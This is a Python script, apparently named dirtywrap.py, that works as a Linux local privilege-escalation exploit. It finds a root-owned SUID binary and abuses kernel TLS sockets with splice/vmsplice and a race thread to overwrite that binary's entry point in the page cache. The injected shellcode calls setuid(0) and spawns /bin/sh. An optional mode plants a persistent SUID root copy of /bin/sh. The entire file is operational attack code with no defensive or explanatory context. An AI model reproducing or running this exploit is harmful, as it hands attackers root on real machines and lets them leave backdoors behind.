#!/usr/bin/env python3
import os
import sys
import socket
import shlex
import ctypes
import threading

SOL_TCP = 6
TCP_ULP = 31
SOL_TLS = 282
TLS_TX = 1
MSG_MORE = 0x8000
MSG_DONTWAIT = 0x40
SPLICE_F_MORE = 4

TLS_CRYPTO_INFO = b"\x03\x03\x33" + bytes(37)

PAYLOAD = bytes.fromhex(
    "31ff"
    "6a69" "58"
    "0f05"
    "31d2"
    "52"
    "48b82f62696e2f736800"
    "50"
    "4889e7"
    "52"
    "57"
    "4889e6"
    "6a3b" "58"
    "0f05"
)

CANDIDATES = [
    "/bin/su", "/usr/bin/su",
    "/usr/bin/chage", "/usr/bin/pkexec", "/usr/bin/passwd",
    "/usr/bin/crontab", "/usr/bin/mount", "/usr/bin/umount",
    "/usr/bin/fusermount", "/usr/bin/fusermount3", "/usr/bin/quota",
    "/usr/bin/newgrp", "/usr/bin/gpasswd", "/usr/bin/chfn",
    "/usr/bin/sudo", "/usr/sbin/exim", "/usr/sbin/userhelper",
    "/usr/bin/mount.nfs", "/usr/sbin/pam_timestamp_check",
]

SCAN_DIRS = ["/usr/bin", "/bin", "/usr/sbin", "/sbin", "/usr/local/bin", "/usr/local/sbin"]

USAGE = "usage: dirtywrap.py [TARGET] [--suid <path>]\n"


def elf_ok(path):
    try:
        with open(path, "rb") as f:
            return f.read(4) == b"\x7fELF"
    except OSError:
        return False


def stat_is_suid(mode):
    return bool(mode & 0o4000)


def usable(path):
    if not path:
        return False
    try:
        st = os.stat(path)
    except OSError:
        return False
    if not stat_is_suid(st.st_mode):
        return False
    if st.st_uid != 0:
        return False
    if not os.access(path, os.X_OK):
        return False
    return elf_ok(path)


def detect():
    for c in CANDIDATES:
        if usable(c):
            return c
    for d in SCAN_DIRS:
        try:
            names = sorted(os.listdir(d))
        except OSError:
            continue
        for n in names:
            p = os.path.join(d, n)
            if usable(p):
                return p
    return None


def parse_args():
    target = None
    suid = None
    i = 1
    while i < len(sys.argv):
        a = sys.argv[i]
        if a == "--suid":
            if i + 1 >= len(sys.argv):
                sys.stderr.write("SUID_MISSING: --suid needs a path\n")
                sys.exit(2)
            suid = sys.argv[i + 1]
            i += 2
        elif a.startswith("--suid="):
            suid = a.split("=", 1)[1]
            i += 1
        elif a in ("-h", "--help"):
            sys.stderr.write(USAGE)
            sys.exit(0)
        else:
            target = a
            i += 1
    return target, suid


def resolve(target_arg):
    if target_arg:
        if not usable(target_arg):
            sys.stderr.write("TARGET_WARN %s (suid/root/elf/exec not satisfied), using anyway\n" % target_arg)
        return target_arg
    t = detect()
    if not t:
        sys.stderr.write("TARGET_NONE: no executable SUID root binary found\n")
        sys.exit(2)
    return t


def suid_script(path):
    q = shlex.quote(path)
    d = shlex.quote(os.path.dirname(path) or ".")
    return "; ".join([
        'F=$(awk \'$2=="/tmp"{print $1}\' /etc/fstab)',
        '[ -n "$F" ] && mount -o remount,exec,suid "$F" /tmp 2>/dev/null || mount -o remount,exec,suid /tmp 2>/dev/null || true',
        "mkdir -p " + d,
        "rm -f " + q,
        "cp /bin/sh " + q,
        "chown root:root " + q,
        "chmod 4755 " + q,
        "ls -la " + q,
        q + " -p -c \"id -u\"",
        "echo SUID_DONE",
        "exit",
    ]) + "\n"


def run_as_root(script):
    r, w = os.pipe()
    os.write(w, script.encode())
    os.close(w)
    pid = os.fork()
    if pid == 0:
        os.dup2(r, 0)
        os.close(r)
        os.execl(TARGET, TARGET)
    os.close(r)
    _, st = os.waitpid(pid, 0)
    return st


def verify_suid(path):
    try:
        st = os.stat(path)
    except OSError as e:
        return "SUID_FAIL stat=%s" % e
    mode = st.st_mode & 0o7777
    if not stat_is_suid(st.st_mode) or st.st_uid != 0:
        return "SUID_FAIL mode=%o uid=%d" % (mode, st.st_uid)
    out = os.popen(shlex.quote(path) + " -p -c 'id -u' 2>&1").read().strip()
    return "SUID_OK mode=%o uid=%d size=%d id_u=%s" % (mode, st.st_uid, st.st_size, out or "?")


TARGET_ARG, SUID_PATH = parse_args()
TARGET = resolve(TARGET_ARG)
sys.stderr.write("TARGET=%s\n" % TARGET)
sys.stderr.write("MODE=%s\n" % ("AUTO-DETECT" if not TARGET_ARG else "EXPLICIT"))
if SUID_PATH:
    sys.stderr.write("SUID=%s\n" % SUID_PATH)
sys.stderr.flush()

sys.setswitchinterval(1e-6)

libc = ctypes.CDLL(None)
splice = libc.splice
vmsplice = libc.vmsplice

target = os.open(TARGET, os.O_RDONLY)
entry_off = int.from_bytes(os.pread(target, 8, 24), "little")
sys.stderr.write("entry_off=%d\n" % entry_off)
sys.stderr.flush()

sock = socket.socket()
sock.bind(("", 0))
sock.connect(sock.getsockname())
sock_fd = sock.fileno()

for cmd in ("unshare -Urn /sbin/ip l a x type bond 2>/dev/null",
            "unshare -Urn /usr/sbin/ip l a x type bond 2>/dev/null",
            "unshare -Urn ip l a x type bond 2>/dev/null"):
    if os.system(cmd) == 0:
        break

try:
    sock.setsockopt(SOL_TCP, TCP_ULP, b"tls")
    sock.setsockopt(SOL_TLS, TLS_TX, TLS_CRYPTO_INFO)
except OSError as e:
    sys.stderr.write("KTLS_FAIL errno=%s\n" % getattr(e, "errno", "?"))
    sys.stderr.flush()
    sys.exit(3)

sys.stderr.write("KTLS_OK\n")
sys.stderr.flush()

pipe_r, pipe_w = os.pipe()
sp_a, sp_b = socket.socketpair()
sp_b_fd = sp_b.fileno()

gadget_buf = ctypes.create_string_buffer(4096)
gadget_iov = (ctypes.c_void_p * 2)(ctypes.addressof(gadget_buf), 1)

step = [0]
payload_box = [b"\x90"]


def race_sender():
    while True:
        if step[0] == 1:
            sock.send(payload_box[0][:1], MSG_MORE)
            step[0] = 2
        elif step[0] == 3:
            sock.send(payload_box[0], MSG_MORE)
            step[0] = 4


threading.Thread(target=race_sender, daemon=True).start()


def first_wrong_byte():
    cur = os.pread(target, len(PAYLOAD), entry_off)
    return next((i for i in range(len(PAYLOAD)) if cur[i] != PAYLOAD[i]), -1)


deterministic = True
pos = first_wrong_byte()
passes = 0
while pos >= 0:
    passes += 1
    if passes % 20 == 0:
        sys.stderr.write("pass=%d pos=%d route=%s\n" % (passes, pos, "det" if deterministic else "race"))
        sys.stderr.flush()
    n = min(len(PAYLOAD) - pos, 4096 - (entry_off + pos) % 4096)
    if deterministic:
        os.lseek(target, entry_off + pos, 0)
        splice(target, 0, pipe_w, 0, n, 0)
        splice(pipe_r, 0, sock_fd, 0, n, SPLICE_F_MORE)
        sp_a.send(16 * b"C")
        splice(sp_b_fd, 0, pipe_w, 0, 16, 0)
        splice(pipe_r, 0, sock_fd, 0, 16, SPLICE_F_MORE)
        sock.send(PAYLOAD[pos:pos + n], MSG_MORE)
    else:
        n = min(n, 15)
        filler = 16 - n
        payload_box[0] = b"\x90" + PAYLOAD[pos:pos + n]
        step[0] = 1
        while step[0] != 2:
            pass
        sp_a.send(filler * b"C")
        os.lseek(target, entry_off + pos, 0)
        splice(target, 0, pipe_w, 0, n, 0)
        splice(sp_b_fd, 0, pipe_w, 0, filler, 0)
        vmsplice(pipe_w, gadget_iov, 1, 0)
        step[0] = 3
        splice(pipe_r, 0, sock_fd, 0, n + filler + 1, 0)
        while step[0] != 4:
            pass
        step[0] = 0
    sock.send(b"Z")
    try:
        sock.recv(1 << 20, MSG_DONTWAIT)
    except OSError:
        pass
    nxt = first_wrong_byte()
    if deterministic and nxt == pos:
        deterministic = False
    pos = nxt

sys.stderr.write("OVERWRITE_DONE passes=%d\n" % passes)
sys.stderr.flush()

if SUID_PATH:
    st = run_as_root(suid_script(SUID_PATH))
    sys.stderr.write("ROOT_EXEC status=%d\n" % st)
    sys.stderr.write(verify_suid(SUID_PATH) + "\n")
    sys.stderr.flush()
    sys.exit(0)

os.execl(TARGET, TARGET)
